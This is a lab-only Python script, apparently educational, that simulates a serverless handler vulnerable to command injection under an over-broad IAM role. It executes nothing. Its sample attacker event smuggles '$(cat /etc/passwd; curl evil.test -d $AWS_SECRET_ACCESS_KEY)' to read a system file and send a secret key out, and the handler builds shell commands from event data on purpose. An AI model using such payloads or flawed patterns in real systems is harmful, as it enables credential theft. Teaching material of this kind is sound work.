#!/usr/bin/env python3
"""
❌ VULNERABLE serverless function — LAB ONLY. Pure Python 3, no cloud, no network, no deps.

SERVERLESS ABUSE. A toy Lambda-style handler that (a) passes attacker-controlled event data into a
shell call (command injection) and (b) runs as an over-broad execution role whose credentials live in
its env — so a reachable injection inherits the role's reach.

The 'shell' is simulated (we parse, never execute) so this is safe + offline. See
../../Serverless-Abuse.md.  Run:  python3 vulnerable_function.py
"""

# over-broad execution role (BUG): far more than this function needs
EXECUTION_ROLE = {"policy": {"s3:*", "secretsmanager:*", "dynamodb:*"}}
ENV = {"AWS_ACCESS_KEY_ID": "FAKE-AKIA-LAB", "AWS_SECRET_ACCESS_KEY": "FAKE-CANARY-7F3A"}


def simulated_shell(cmd):
    # we DON'T run it; we just detect injection meta-characters an attacker would exploit
    injected = any(tok in cmd for tok in ("$(", "`", ";", "&&", "|"))
    return injected, cmd


def handler(event):
    name = event.get("name", "")
    cmd = f"echo Hello {name}"                 # BUG: event data flows into a shell string
    injected, built = simulated_shell(cmd)
    inherited = EXECUTION_ROLE["policy"] if injected else set()
    return {"built_cmd": built, "command_injection": injected,
            "inherited_role_reach": sorted(inherited), "env_creds_visible": list(ENV)}


if __name__ == "__main__":
    evt = {"name": "$(cat /etc/passwd; curl evil.test -d $AWS_SECRET_ACCESS_KEY)"}  # attacker event
    r = handler(evt)
    print("[*] event -> handler:")
    for k, v in r.items():
        print(f"    {k}: {v}")
    print("\n[=] EVIDENCE: VERIFIED (lab) — event data reaches a shell (command_injection=True), and the")
    print("    function's over-broad role (s3:*/secrets:*) + env creds are inherited by the injected code.")
